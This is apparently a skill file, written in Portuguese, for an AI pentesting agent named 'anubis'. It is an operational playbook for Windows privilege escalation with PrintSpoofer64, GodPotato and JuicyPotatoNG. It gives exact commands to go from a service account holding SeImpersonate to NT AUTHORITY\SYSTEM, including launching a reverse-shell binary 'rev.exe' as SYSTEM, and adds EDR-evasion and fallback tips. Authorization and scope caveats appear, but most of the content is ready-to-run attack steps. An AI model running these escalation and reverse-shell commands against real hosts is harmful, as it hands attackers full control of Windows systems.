---
name: potato
description: Estrutura exata de uso da familia Potato (PrintSpoofer64.exe, GodPotato-NET4.exe, JuicyPotatoNG) para escalar de conta de servico com SeImpersonate/SeAssignPrimaryToken ate NT AUTHORITY\SYSTEM no Windows, servido de /opt/privesc.
license: Apache-2.0
metadata:
  author: anubis
  category: post-exploitation
---

# Playbook CLI da familia Potato

> Operacao autorizada e so. O conteudo aqui vale exclusivamente dentro do escopo e
> do RoE carregados em ``anubis.guard``. Alvo fora de escopo: encerre na hora.

## Quando usar
Quando voce ja tem execucao de comando num host Windows rodando como conta de
servico (MSSQL ``svc_sql``, IIS ``iis apppool``, ``LOCAL SERVICE``,
``NETWORK SERVICE``) e ``whoami /priv`` mostra ``SeImpersonatePrivilege`` ou
``SeAssignPrimaryTokenPrivilege`` como ``Enabled``. Esse e o caminho mais direto e
confiavel de conta de servico ate SYSTEM, porque esses privilegios permitem assumir
um token mais poderoso que o abuso da familia Potato entrega. A decisao de qual
binario usar sai da skill ``windows-privesc``; aqui esta a sintaxe exata de cada um.

Se ``whoami /priv`` nao lista nenhum dos dois privilegios, esta skill nao se aplica:
volte para ``windows-privesc`` e procure outro vetor (servico reconfiguravel,
unquoted path, credencial em claro).

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host ja
  comprometido precisa estar in-scope.
- ``SeImpersonate`` ou ``SeAssignPrimaryToken`` habilitado (confirme com
  ``whoami /priv``), diretorio gravavel (``C:\Windows\Temp``) e o binario servido de
  ``/opt/privesc``.
- Perfil de ruido definido: alguns Potatoes sao conhecidos por EDR. O objetivo aqui
  e um PoC minimo de SYSTEM, nao estabelecer persistencia.
- Arquitetura e framework conferidos: os binarios x64 pedem processo 64 bits, e o
  GodPotato depende da versao de .NET Framework presente no alvo.

## Procedimento
Binarios servidos pelo sandbox em ``/opt/privesc``: ``PrintSpoofer64.exe``,
``GodPotato-NET4.exe``, ``JuicyPotatoNG.exe``.

Docs oficiais:
- https://github.com/itm4n/PrintSpoofer
- https://github.com/BeichenDream/GodPotato
- https://github.com/antonioCoco/JuicyPotatoNG

Confirme o privilegio antes de qualquer coisa:
```
whoami /priv | findstr /i "Impersonate AssignPrimaryToken"
```
Se a coluna de estado vier como ``Disabled``, pare aqui: o abuso nao funciona com o
privilegio desabilitado, e insistir so gera ruido.

PrintSpoofer (``PrintSpoofer64.exe``) - primeira opcao com spooler ativo
(Windows 10 / Server 2016-2019), abusa de named pipe do Print Spooler:
```
PrintSpoofer64.exe -i -c cmd                        # shell SYSTEM interativo
PrintSpoofer64.exe -c "C:\Windows\Temp\rev.exe"     # executa um comando/binario
```
Flags: ``-i`` interativo (reutiliza a sessao atual), ``-c <cmd>`` comando a
executar como SYSTEM, ``-d <sessao>`` id de sessao de destino. E a opcao mais limpa
quando o servico Spooler esta rodando, porque nao depende de CLSID nem de porta
externa.

GodPotato (``GodPotato-NET4.exe``) - opcao mais universal (Windows 8-11 /
Server 2012-2022), abusa de DCOM/RPC; requer .NET Framework:
```
GodPotato-NET4.exe -cmd "cmd /c whoami"             # prova rapida
GodPotato-NET4.exe -cmd "C:\Windows\Temp\rev.exe"
```
Flags: ``-cmd <linha>`` comando a executar como SYSTEM. Para alvos mais antigos
existem ``GodPotato-NET35.exe`` e ``GodPotato-NET2.exe`` (mesma sintaxe), escolhidos
pela versao de .NET instalada. E a escolha mais confiavel quando o Spooler esta
desligado, porque cobre uma faixa ampla de versoes de Windows.

JuicyPotatoNG (``JuicyPotatoNG.exe``) - quando PrintSpoofer nao serve e ha
CLSID/porta utilizavel:
```
JuicyPotatoNG.exe -t * -p "C:\Windows\Temp\rev.exe"
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"
```
Flags: ``-t <modo>`` tipo de token (``*`` tenta ambos), ``-p <programa>`` o
executavel a lancar, ``-a <args>`` argumentos passados a esse executavel,
``-c <CLSID>`` CLSID alternativo quando o padrao esta bloqueado. Deixe por ultimo:
depende de um CLSID valido para a versao do alvo, o que o torna mais fragil que os
outros dois.

Ordem de escolha (detalhe na skill ``windows-privesc``):
1. ``PrintSpoofer64.exe`` (spooler ativo, mais simples e limpo).
2. ``GodPotato-NET4.exe`` (mais universal; use quando PrintSpoofer falha ou o
   Spooler esta desligado).
3. ``JuicyPotatoNG.exe`` (quando ha CLSID/porta e os anteriores nao servem).

RoguePotato (nao incluso como binario unico aqui) exige um redirector OXID na porta
135 a partir de um host atacante alcancavel; use so nesse cenario especifico, quando
nenhuma das tres opcoes locais funciona.

Regras criticas de correcao:
- Confirme ``SeImpersonate``/``SeAssignPrimaryToken`` como ``Enabled`` antes de
  disparar; ``Disabled`` nao funciona.
- Para prova, rode primeiro ``whoami`` (via ``-c``/``-cmd``/``-a``) e capture a
  saida ``nt authority\system`` antes de qualquer acao maior. A prova vem antes do
  payload.
- Aponte qualquer reverse shell apenas para host do sandbox/escopo; nunca para fora.
- Nao deixe binario nem payload residual no alvo alem do estritamente necessario
  para o PoC; remova o que der.

Recuperacao de falha:
- PrintSpoofer falha de imediato: o servico Spooler pode estar desativado; troque
  para ``GodPotato-NET4.exe``.
- GodPotato acusa erro de .NET: tente a build NET35/NET2 conforme o framework
  instalado no alvo.
- JuicyPotatoNG com CLSID bloqueado: passe ``-c`` com outro CLSID valido para
  aquela versao de Windows (a doc oficial lista os CLSIDs por versao).
- Bloqueio por EDR: reduza a janela de execucao e prefira
  ``-c "cmd /c <comando unico>"`` para uma prova pontual em vez de abrir shell
  interativo.

Em caso de duvida, consulte web_search com:
`site:github.com PrintSpoofer OR GodPotato OR JuicyPotatoNG <erro ou flag>`

## Evidência a capturar
- Saida de ``whoami /priv`` confirmando o privilegio, e a saida do Potato com o
  comando exato que o gerou,
- Prova de SYSTEM (``whoami`` = nt authority\system) a partir do processo elevado,
- Nome/versao do binario servido, vinculado ao ``exploitation_graph``.

## Saída esperada
Confirmacao verificavel de ``NT AUTHORITY\SYSTEM`` a partir da conta de servico
inicial, com o comando exato, o PoC minimo e a evidencia vinculada ao finding.
